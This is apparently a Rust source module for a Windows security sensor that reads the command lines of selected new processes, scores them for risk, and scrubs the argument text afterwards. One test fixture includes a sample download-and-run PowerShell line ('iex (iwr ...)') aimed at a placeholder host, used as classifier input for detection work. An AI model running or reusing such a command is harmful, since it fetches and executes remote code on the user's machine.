//! Selective asynchronous launch metadata. Arguments are classified transiently and never journaled.

use std::ffi::c_void;
use std::mem::{size_of, transmute};
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering, compiler_fence};
use std::sync::mpsc::{Receiver, RecvTimeoutError, SyncSender, TrySendError, sync_channel};
use std::sync::{Mutex, OnceLock, PoisonError};
use std::time::{Duration, Instant};

use r13_analytics::security::{assess_security, classify_launch, selected_launch};
use r13_model::{Evidence, Observation, ObservationKind, ProcessKey, SecurityEventKind, SourceId, Timestamp};
use r13_winsec::handle::OwnedHandle;
use windows::Win32::Foundation::{FILETIME, HANDLE};
use windows::Win32::System::Threading::{GetProcessTimes, OpenProcess, PROCESS_QUERY_LIMITED_INFORMATION};

use crate::core::{Input, SensorSignal};
use crate::runtime::identity::ImageBook;
use crate::runtime::supervise::{BoardState, RunEnd, SensorContext};

const SOURCE: SourceId = SourceId::ProcessExecution;
const MAX_JOBS: usize = 128;
const MAX_COMMAND_BYTES: usize = 128 * 1024 + 256;
const MAX_JOB_AGE: Duration = Duration::from_secs(5);
const WAIT: Duration = Duration::from_millis(250);
const COMMAND_LINE_INFORMATION: u32 = 60;
const LENGTH_MISMATCH: i32 = 0xc0000004u32 as i32;
const BUFFER_TOO_SMALL: i32 = 0xc0000023u32 as i32;

static SENDER: OnceLock<Mutex<Option<SyncSender<Job>>>> = OnceLock::new();
static RUNNING: AtomicBool = AtomicBool::new(false);
static LOST: AtomicU64 = AtomicU64::new(0);

type QueryProcess = unsafe extern "system" fn(HANDLE, u32, *mut c_void, u32, *mut u32) -> i32;

#[link(name = "kernel32")]
unsafe extern "system" {
    fn GetModuleHandleW(name: *const u16) -> *mut c_void;
    fn GetProcAddress(module: *mut c_void, name: *const u8) -> *mut c_void;
}

#[derive(Debug)]
struct Job {
    process: ProcessKey,
    image: String,
    parent_image: Option<String>,
    at: Timestamp,
    offered: Instant,
}

fn lost() {
    let mut current = LOST.load(Ordering::Relaxed);
    loop {
        match LOST.compare_exchange_weak(current, current.saturating_add(1), Ordering::Relaxed, Ordering::Relaxed) {
            Ok(_) => break,
            Err(updated) => current = updated,
        }
    }
}

fn exact_process(process: ProcessKey) -> bool {
    process.is_exact() && process.pid != 0 && process.pid & 3 == 0
}

fn job_from(observation: &Observation, book: Option<&ImageBook>) -> Option<Job> {
    let ObservationKind::ProcessStarted { process, parent, creator, image, .. } = &observation.kind else {
        return None;
    };
    if !exact_process(*process) || !selected_launch(image) {
        return None;
    }
    let parent_image = creator
        .or(*parent)
        .filter(ProcessKey::is_exact)
        .and_then(|key| book.and_then(|book| book.wait_for(key, Duration::ZERO)))
        .map(|entry| entry.image);
    Some(Job { process: *process, image: image.clone(), parent_image, at: observation.at, offered: Instant::now() })
}

/// Offers selected *new* launches without waiting for a query or queue capacity.
pub fn offer(observation: &Observation, book: Option<&ImageBook>) {
    let Some(job) = job_from(observation, book) else {
        if matches!(&observation.kind, ObservationKind::ProcessStarted { process, image, .. }
            if selected_launch(image) && !exact_process(*process))
        {
            lost();
        }
        return;
    };
    let sender = SENDER.get_or_init(|| Mutex::new(None)).lock().unwrap_or_else(PoisonError::into_inner).clone();
    match sender {
        Some(sender) => {
            if sender.try_send(job).is_err() {
                lost();
            }
        }
        None => lost(),
    }
}

struct Registration;
impl Registration {
    fn start() -> Result<(Self, Receiver<Job>), String> {
        if RUNNING.compare_exchange(false, true, Ordering::AcqRel, Ordering::Acquire).is_err() {
            return Err("security.launch_worker_already_running".into());
        }
        let (sender, receiver) = sync_channel(MAX_JOBS);
        *SENDER.get_or_init(|| Mutex::new(None)).lock().unwrap_or_else(PoisonError::into_inner) = Some(sender);
        Ok((Self, receiver))
    }
}
impl Drop for Registration {
    fn drop(&mut self) {
        SENDER.get_or_init(|| Mutex::new(None)).lock().unwrap_or_else(PoisonError::into_inner).take();
        RUNNING.store(false, Ordering::Release);
    }
}

// These buffers deliberately have no Debug implementation: even error paths
// must not accidentally format argument contents.
struct QueryBuffer(Vec<usize>);
impl Drop for QueryBuffer {
    fn drop(&mut self) {
        for word in &mut self.0 {
            // SAFETY: each word is writable within this exclusively owned buffer.
            unsafe { std::ptr::write_volatile(word, 0) };
        }
        compiler_fence(Ordering::SeqCst);
    }
}

struct CommandLine(String);
impl Drop for CommandLine {
    fn drop(&mut self) {
        // SAFETY: zero bytes form valid UTF-8, and the string is never used again.
        for byte in unsafe { self.0.as_mut_vec() } {
            // SAFETY: bytes are exclusively owned and valid for writes.
            unsafe { std::ptr::write_volatile(byte, 0) };
        }
        compiler_fence(Ordering::SeqCst);
    }
}

#[derive(Debug)]
enum ReadError {
    Skipped(String),
    Unavailable(String),
}

#[repr(C)]
#[derive(Clone, Copy)]
struct UnicodeString {
    length: u16,
    maximum_length: u16,
    buffer: usize,
}

fn resolve_query() -> Result<QueryProcess, String> {
    let name: Vec<u16> = "ntdll.dll\0".encode_utf16().collect();
    // SAFETY: name is terminated; ntdll is loaded throughout this process lifetime.
    let module = unsafe { GetModuleHandleW(name.as_ptr()) };
    if module.is_null() {
        return Err("security.command_line_query_unavailable".into());
    }
    // SAFETY: module is live and the export name is terminated.
    let function = unsafe { GetProcAddress(module, c"NtQueryInformationProcess".as_ptr().cast()) };
    if function.is_null() {
        return Err("security.command_line_query_unsupported".into());
    }
    // SAFETY: this named ntdll export has the NTAPI signature declared above.
    Ok(unsafe { transmute::<*mut c_void, QueryProcess>(function) })
}

fn process_key(handle: HANDLE, pid: u32) -> Result<ProcessKey, ReadError> {
    let (mut created, mut exited, mut kernel, mut user) =
        (FILETIME::default(), FILETIME::default(), FILETIME::default(), FILETIME::default());
    // SAFETY: the query-only handle is held open; all four output pointers are valid.
    unsafe { GetProcessTimes(handle, &mut created, &mut exited, &mut kernel, &mut user) }
        .map_err(|error| ReadError::Skipped(format!("security.command_line_instance_{:08x}", error.code().0 as u32)))?;
    let created = (u64::from(created.dwHighDateTime) << 32) | u64::from(created.dwLowDateTime);
    if created == 0 {
        return Err(ReadError::Skipped("security.command_line_instance_unknown".into()));
    }
    Ok(ProcessKey::new(pid, created))
}

fn decode(buffer: &QueryBuffer, used: usize) -> Result<CommandLine, ReadError> {
    let invalid = || ReadError::Unavailable("security.command_line_layout_unsupported".into());
    let capacity = buffer.0.len() * size_of::<usize>();
    if used < size_of::<UnicodeString>() || used > capacity {
        return Err(invalid());
    }
    // SAFETY: the complete integer-only header is present in this aligned buffer.
    let header = unsafe { buffer.0.as_ptr().cast::<UnicodeString>().read() };
    if header.length > header.maximum_length || header.length & 1 != 0 || header.maximum_length & 1 != 0 {
        return Err(invalid());
    }
    if header.length == 0 {
        return Ok(CommandLine(String::new()));
    }
    let base = buffer.0.as_ptr() as usize;
    let start = header.buffer.checked_sub(base).ok_or_else(invalid)?;
    let end = start.checked_add(header.maximum_length as usize).ok_or_else(invalid)?;
    if start < size_of::<UnicodeString>() || start & 1 != 0 || end > used {
        return Err(invalid());
    }
    // SAFETY: alignment, range and length were checked above against our owned allocation.
    let units = unsafe { std::slice::from_raw_parts(header.buffer as *const u16, header.length as usize / 2) };
    // Validate before allocating a UTF-8 copy, so invalid UTF-16 cannot leave a
    // partially decoded copy outside the explicitly scrubbed owner.
    if char::decode_utf16(units.iter().copied()).any(|unit| unit.is_err()) {
        return Err(ReadError::Unavailable("security.command_line_invalid_utf16".into()));
    }
    String::from_utf16(units)
        .map(CommandLine)
        .map_err(|_| ReadError::Unavailable("security.command_line_invalid_utf16".into()))
}

fn read_command_line(query: QueryProcess, expected: ProcessKey) -> Result<CommandLine, ReadError> {
    if !exact_process(expected) {
        return Err(ReadError::Unavailable("security.command_line_weak_instance".into()));
    }
    // SAFETY: the key's PID is canonical; requested access is limited metadata query only.
    let raw = unsafe { OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, false, expected.pid) }
        .map_err(|error| ReadError::Skipped(format!("security.command_line_open_{:08x}", error.code().0 as u32)))?;
    // SAFETY: successful OpenProcess returned a fresh handle owned by this scope.
    let handle = unsafe { OwnedHandle::from_raw(raw) }
        .ok_or_else(|| ReadError::Unavailable("security.command_line_invalid_handle".into()))?;
    if process_key(handle.as_raw(), expected.pid)? != expected {
        return Err(ReadError::Skipped("security.command_line_process_reused".into()));
    }
    let mut capacity = 4096usize;
    for _ in 0..4 {
        if capacity > MAX_COMMAND_BYTES {
            return Err(ReadError::Unavailable("security.command_line_capacity".into()));
        }
        let mut buffer = QueryBuffer(vec![0usize; capacity.div_ceil(size_of::<usize>())]);
        let mut used = 0;
        // SAFETY: the handle pins the verified instance and buffer is aligned,
        // initialized and writable for the supplied capacity. No remote-memory API is used.
        let status = unsafe {
            query(
                handle.as_raw(),
                COMMAND_LINE_INFORMATION,
                buffer.0.as_mut_ptr().cast(),
                (buffer.0.len() * size_of::<usize>()) as u32,
                &mut used,
            )
        };
        if status == LENGTH_MISMATCH || status == BUFFER_TOO_SMALL {
            capacity = (used as usize).max(capacity * 2);
            continue;
        }
        if status < 0 {
            let reason = format!("security.command_line_ntstatus_{:08x}", status as u32);
            return Err(if matches!(status as u32, 0xc0000002 | 0xc0000003) {
                ReadError::Unavailable(reason)
            } else {
                ReadError::Skipped(reason)
            });
        }
        return decode(&buffer, used as usize);
    }
    Err(ReadError::Unavailable("security.command_line_unstable".into()))
}

fn launch_observation(job: &Job, command_line: Option<&str>) -> Option<Observation> {
    let mut event = classify_launch(&job.image, job.parent_image.as_deref(), command_line);
    if event.kind != SecurityEventKind::RecoveryChanged && assess_security(&event, None, false, false).score == 0 {
        return None;
    }
    event.process = Some(job.process);
    event.reported_utc_ms = Some(job.at.utc_ms);
    Some(Observation {
        at: job.at,
        source: SOURCE,
        evidence: Evidence::Derived,
        kind: ObservationKind::Security { event },
    })
}

/// Returns whether arguments were enriched, independently of whether their
/// evidence merited a finding. An exited/protected instance loses enrichment,
/// not its already observed process start or its exact actor identity.
fn process_job(ctx: &SensorContext, query: QueryProcess, job: &Job) -> Result<bool, String> {
    let command = match read_command_line(query, job.process) {
        Ok(command) => Some(command),
        Err(ReadError::Skipped(_)) => None,
        Err(ReadError::Unavailable(reason)) => {
            lost();
            return Err(reason);
        }
    };
    let enriched = command.is_some();
    let observation = launch_observation(job, command.as_ref().map(|command| command.0.as_str()));
    drop(command);
    if let Some(observation) = observation {
        match ctx.tx.try_send(Input::Sensor { source: SOURCE, signal: SensorSignal::Observation(observation) }) {
            Ok(()) => {}
            Err(TrySendError::Full(_)) => lost(),
            Err(TrySendError::Disconnected(_)) => {
                lost();
                return Err("security.launch_delivery_disconnected".into());
            }
        }
    }
    Ok(enriched)
}

fn pulse(ctx: &SensorContext) {
    let _ = ctx.tx.try_send(Input::Sensor { source: SOURCE, signal: SensorSignal::Alive });
    let _ = ctx.tx.try_send(Input::Sensor {
        source: SOURCE,
        signal: SensorSignal::EventsLost { total: LOST.load(Ordering::Relaxed) },
    });
}

/// The independently supervised selective query worker. Queue waits are at most 250 ms.
pub fn run(ctx: &SensorContext) -> RunEnd {
    let query = match resolve_query() {
        Ok(query) => query,
        Err(reason) => return RunEnd::Failed(reason),
    };
    // Establish support before claiming subscription: the export may exist on
    // a Windows build whose command-line information class is unsupported.
    // Probe only this process; the transient result is immediately scrubbed.
    use windows::Win32::System::Threading::{GetCurrentProcess, GetCurrentProcessId};
    // SAFETY: these calls name our live process, not an external or guessed PID.
    let own_key = match process_key(unsafe { GetCurrentProcess() }, unsafe { GetCurrentProcessId() }) {
        Ok(key) => key,
        Err(ReadError::Skipped(reason) | ReadError::Unavailable(reason)) => return RunEnd::Failed(reason),
    };
    match read_command_line(query, own_key) {
        Ok(command) => drop(command),
        Err(ReadError::Skipped(reason) | ReadError::Unavailable(reason)) => return RunEnd::Failed(reason),
    }
    let (_registration, receiver) = match Registration::start() {
        Ok(registration) => registration,
        Err(reason) => return RunEnd::Failed(reason),
    };
    ctx.signal(SOURCE, SensorSignal::Subscribed);
    ctx.signal(SOURCE, SensorSignal::Partial { reason: "security.sampled".into() });
    ctx.board
        .set(SOURCE, BoardState::Working { detail: "selected launch command metadata; bounded async query".into() });
    let mut alive = Instant::now().checked_sub(Duration::from_secs(1)).unwrap_or_else(Instant::now);
    let mut missing_arguments = 0u64;
    loop {
        if ctx.stopping() {
            break;
        }
        if alive.elapsed() >= Duration::from_secs(1) {
            pulse(ctx);
            ctx.board.set(
                SOURCE,
                BoardState::Working {
                    detail: format!("selected launch metadata; sampled arguments; unavailable={missing_arguments}"),
                },
            );
            alive = Instant::now();
        }
        let job = match receiver.recv_timeout(WAIT) {
            Ok(job) => job,
            Err(RecvTimeoutError::Timeout) => continue,
            Err(RecvTimeoutError::Disconnected) => return RunEnd::Failed("security.launch_queue_disconnected".into()),
        };
        if ctx.stopping() {
            lost();
            break;
        }
        if job.offered.elapsed() > MAX_JOB_AGE {
            lost();
            continue;
        }
        match process_job(ctx, query, &job) {
            Ok(true) => {}
            Ok(false) => missing_arguments = missing_arguments.saturating_add(1),
            Err(reason) => {
                pulse(ctx);
                return RunEnd::Failed(reason);
            }
        }
    }
    pulse(ctx);
    ctx.signal(SOURCE, SensorSignal::Stopped { reason: r13_model::reason::STOPPED.into() });
    ctx.board.set(SOURCE, BoardState::Stopped);
    RunEnd::Stopped
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::runtime::supervise::Board;
    use std::sync::Arc;
    static REGISTRATION_TEST: Mutex<()> = Mutex::new(());
    static QUERY_READS: AtomicU64 = AtomicU64::new(0);

    fn context(capacity: usize) -> (SensorContext, Receiver<Input>) {
        let (tx, receiver) = sync_channel(capacity);
        (SensorContext { tx, stop: Arc::new(AtomicBool::new(false)), board: Arc::new(Board::new()) }, receiver)
    }

    fn own_job() -> Job {
        use windows::Win32::System::Threading::{GetCurrentProcess, GetCurrentProcessId};
        // SAFETY: only our live test process is queried; arguments are never executed.
        let process = process_key(unsafe { GetCurrentProcess() }, unsafe { GetCurrentProcessId() }).unwrap();
        Job {
            process,
            image: "powershell.exe".into(),
            parent_image: Some("WINWORD.EXE".into()),
            at: Timestamp::new(1234, 2),
            offered: Instant::now(),
        }
    }

    unsafe extern "system" fn denied_query(_: HANDLE, _: u32, _: *mut c_void, _: u32, _: *mut u32) -> i32 {
        QUERY_READS.fetch_add(1, Ordering::Relaxed);
        0xc0000022u32 as i32 // STATUS_ACCESS_DENIED: argument enrichment only.
    }

    unsafe extern "system" fn terminated_query(_: HANDLE, _: u32, _: *mut c_void, _: u32, _: *mut u32) -> i32 {
        0xc000010au32 as i32 // STATUS_PROCESS_IS_TERMINATING.
    }

    unsafe extern "system" fn invalid_query(_: HANDLE, _: u32, _: *mut c_void, _: u32, used: *mut u32) -> i32 {
        // SAFETY: the query contract supplies a valid writable length pointer.
        unsafe { used.write(1) };
        0 // A successful API response with a truncated header is a real problem.
    }

    unsafe extern "system" fn feature_query(
        _: HANDLE,
        _: u32,
        buffer: *mut c_void,
        capacity: u32,
        used: *mut u32,
    ) -> i32 {
        // Classifier input only; the text is never launched, downloaded or retained.
        let units: Vec<u16> =
            "powershell -EncodedCommand TEST iex (iwr https://example.invalid/test)".encode_utf16().collect();
        let bytes = size_of::<UnicodeString>() + (units.len() + 1) * 2;
        // SAFETY: the query contract supplies this writable output pointer.
        unsafe { used.write(bytes as u32) };
        if bytes > capacity as usize {
            return BUFFER_TOO_SMALL;
        }
        // SAFETY: this test callback is called only by read_command_line, whose
        // aligned owned buffer is writable for the advertised capacity.
        unsafe {
            let text = buffer.cast::<u8>().add(size_of::<UnicodeString>()).cast::<u16>();
            std::ptr::copy_nonoverlapping(units.as_ptr(), text, units.len());
            text.add(units.len()).write(0);
            buffer.cast::<UnicodeString>().write(UnicodeString {
                length: (units.len() * 2) as u16,
                maximum_length: ((units.len() + 1) * 2) as u16,
                buffer: text as usize,
            });
        }
        0
    }

    fn start(kind: ObservationKind) -> Observation {
        Observation { at: Timestamp::new(1, 2), source: SourceId::KernelProcess, evidence: Evidence::Observed, kind }
    }

    #[test]
    fn only_new_selected_exact_instances_are_offered() {
        let key = ProcessKey::new(100, 7);
        let started = |process, image: &str| {
            start(ObservationKind::ProcessStarted {
                process,
                parent: None,
                creator: None,
                image: image.into(),
                session: 1,
            })
        };
        assert!(job_from(&started(key, "C:\\Windows\\System32\\cmd.exe"), None).is_some());
        assert!(job_from(&started(ProcessKey::weak(100), "cmd.exe"), None).is_none());
        assert!(job_from(&started(key, "notes.exe"), None).is_none());
        assert!(
            job_from(
                &start(ObservationKind::ProcessSeen {
                    process: key,
                    parent: None,
                    image: "cmd.exe".into(),
                    session: 1
                }),
                None
            )
            .is_none()
        );
    }

    #[test]
    fn actual_creator_metadata_wins_over_a_declared_parent() {
        let book = ImageBook::new();
        let parent = ProcessKey::new(100, 1);
        let creator = ProcessKey::new(104, 2);
        book.record(parent, "C:\\Windows\\explorer.exe", 1);
        book.record(creator, "C:\\Program Files\\Office\\WINWORD.EXE", 1);
        let observation = start(ObservationKind::ProcessStarted {
            process: ProcessKey::new(108, 3),
            parent: Some(parent),
            creator: Some(creator),
            image: "powershell.exe".into(),
            session: 1,
        });
        let job = job_from(&observation, Some(&book)).unwrap();
        assert_eq!(job.parent_image.as_deref(), Some("C:\\Program Files\\Office\\WINWORD.EXE"));
    }

    #[test]
    fn bounded_offer_queue_can_restart_without_feeding_the_previous_receiver() {
        let _serial = REGISTRATION_TEST.lock().unwrap();
        let (_first, receiver) = Registration::start().unwrap();
        let key = ProcessKey::new(100, 7);
        let observation = start(ObservationKind::ProcessStarted {
            process: key,
            parent: None,
            creator: None,
            image: "cmd.exe".into(),
            session: 1,
        });
        let before = LOST.load(Ordering::Relaxed);
        for _ in 0..MAX_JOBS + 1 {
            offer(&observation, None);
        }
        assert_eq!(LOST.load(Ordering::Relaxed), before + 1);
        assert_eq!(receiver.try_iter().count(), MAX_JOBS);
        drop(_first);
        let (_second, next) = Registration::start().unwrap();
        offer(&observation, None);
        assert_eq!(next.try_recv().unwrap().process, key);
        assert!(receiver.try_recv().is_err());
    }

    #[test]
    fn idle_worker_reports_partial_and_stops_after_a_bounded_queue_wait() {
        use crate::runtime::supervise::Board;
        use std::sync::Arc;
        let _serial = REGISTRATION_TEST.lock().unwrap();
        let (tx, receiver) = sync_channel(64);
        let stop = Arc::new(AtomicBool::new(false));
        let context = SensorContext { tx, stop: stop.clone(), board: Arc::new(Board::new()) };
        let worker = std::thread::spawn(move || run(&context));
        loop {
            if let Input::Sensor { source: SOURCE, signal: SensorSignal::Partial { reason } } =
                receiver.recv_timeout(Duration::from_secs(2)).expect("worker health")
            {
                assert_eq!(reason, "security.sampled");
                break;
            }
        }
        let stopping = Instant::now();
        stop.store(true, Ordering::SeqCst);
        assert_eq!(worker.join().unwrap(), RunEnd::Stopped);
        assert!(stopping.elapsed() < Duration::from_secs(1), "250ms receive deadline plus scheduling margin");
        assert!(SENDER.get().unwrap().lock().unwrap().is_none());
    }

    #[test]
    fn forged_unicode_pointers_and_short_headers_are_refused() {
        let mut buffer = QueryBuffer(vec![0; 16]);
        assert!(decode(&buffer, 1).is_err());
        let header = UnicodeString { length: 2, maximum_length: 2, buffer: usize::MAX };
        // SAFETY: the buffer is aligned and large enough for this integer-only header.
        unsafe { buffer.0.as_mut_ptr().cast::<UnicodeString>().write(header) };
        assert!(decode(&buffer, 16 * size_of::<usize>()).is_err());
    }

    #[test]
    fn read_only_native_query_reads_only_our_safe_test_process() {
        use windows::Win32::System::Threading::{GetCurrentProcess, GetCurrentProcessId};
        let query = resolve_query().expect("native query export");
        // SAFETY: these calls return the current process and its canonical PID.
        let key = process_key(unsafe { GetCurrentProcess() }, unsafe { GetCurrentProcessId() }).unwrap();
        let command = read_command_line(query, key).expect("query the test process metadata");
        assert!(!command.0.is_empty());
        let reused = ProcessKey::new(key.pid, key.created + 1);
        assert!(
            matches!(read_command_line(query, reused), Err(ReadError::Skipped(reason)) if reason == "security.command_line_process_reused")
        );
        eprintln!("process_execution read-only smoke: own-instance command query succeeded; contents omitted");
    }

    #[test]
    fn exited_or_protected_argument_queries_do_not_lose_the_observed_start_or_add_history_noise() {
        let _serial = REGISTRATION_TEST.lock().unwrap();
        let job = own_job();
        let fallback = classify_launch(&job.image, job.parent_image.as_deref(), None);
        assert_eq!(assess_security(&fallback, None, false, false).score, 0);
        assert!(launch_observation(&job, None).is_none(), "metadata-only zero-risk starts remain in process history");
        let (ctx, receiver) = context(64);
        let before = LOST.load(Ordering::Relaxed);
        for query in [denied_query as QueryProcess, terminated_query] {
            assert!(!process_job(&ctx, query, &job).unwrap());
        }
        let mut already_gone = own_job();
        already_gone.process = ProcessKey::new(0xfffffffcu32, 1);
        assert!(!process_job(&ctx, denied_query, &already_gone).unwrap());
        assert_eq!(LOST.load(Ordering::Relaxed), before);
        assert!(receiver.try_recv().is_err(), "no synthetic finding or error health message is emitted");
        pulse(&ctx);
        let messages: Vec<_> = receiver.try_iter().collect();
        assert!(messages.iter().any(|input| matches!(input, Input::Sensor { source: SOURCE,
            signal: SensorSignal::EventsLost { total } } if *total == before)));
        assert!(
            !messages.iter().any(|input| matches!(
                input,
                Input::Sensor { signal: SensorSignal::Partial { .. } | SensorSignal::Observation(_), .. }
            )),
            "sampled coverage is not replaced by a per-process error"
        );
    }

    #[test]
    fn a_reused_pid_cannot_supply_arguments_or_replace_the_original_actor() {
        let _serial = REGISTRATION_TEST.lock().unwrap();
        let mut job = own_job();
        job.process.created -= 1; // An older observed instance of the currently occupied PID.
        let original = job.process;
        QUERY_READS.store(0, Ordering::Relaxed);
        let (ctx, receiver) = context(64);
        let before = LOST.load(Ordering::Relaxed);
        assert!(!process_job(&ctx, denied_query, &job).unwrap());
        assert_eq!(QUERY_READS.load(Ordering::Relaxed), 0, "creation time is checked before querying arguments");
        assert_eq!(job.process, original, "the observed instance is never rewritten to the PID's new occupant");
        assert_eq!(LOST.load(Ordering::Relaxed), before);
        assert!(receiver.try_recv().is_err());
    }

    #[test]
    fn malformed_query_results_and_real_delivery_losses_still_count() {
        let _serial = REGISTRATION_TEST.lock().unwrap();
        let job = own_job();
        let (ctx, events) = context(64);
        let before = LOST.load(Ordering::Relaxed);
        assert_eq!(process_job(&ctx, invalid_query, &job), Err("security.command_line_layout_unsupported".into()));
        assert_eq!(LOST.load(Ordering::Relaxed), before + 1);
        assert!(events.try_recv().is_err());
        let (full, _receiver) = context(0);
        assert!(process_job(&full, feature_query, &job).unwrap());
        assert_eq!(LOST.load(Ordering::Relaxed), before + 2, "a full delivery queue is a real lost finding");
        let (closed, receiver) = context(1);
        drop(receiver);
        assert_eq!(process_job(&closed, feature_query, &job), Err("security.launch_delivery_disconnected".into()));
        assert_eq!(LOST.load(Ordering::Relaxed), before + 3);
        assert!(process_job(&ctx, feature_query, &job).unwrap());
        let Input::Sensor { source, signal: SensorSignal::Observation(observation) } = events.try_recv().unwrap()
        else {
            panic!("a scored launch is still delivered")
        };
        assert_eq!(source, SOURCE);
        let ObservationKind::Security { event } = observation.kind else { unreachable!() };
        assert_eq!(event.process, Some(job.process));
        assert_eq!(event.reported_utc_ms, Some(job.at.utc_ms));
        assert!(event.has(r13_model::SecurityFlag::Encoded));
        let serialized = serde_json::to_string(&event).unwrap();
        assert!(
            !serialized.contains("example.invalid") && !serialized.contains("TEST"),
            "arguments never enter metadata"
        );
    }
}
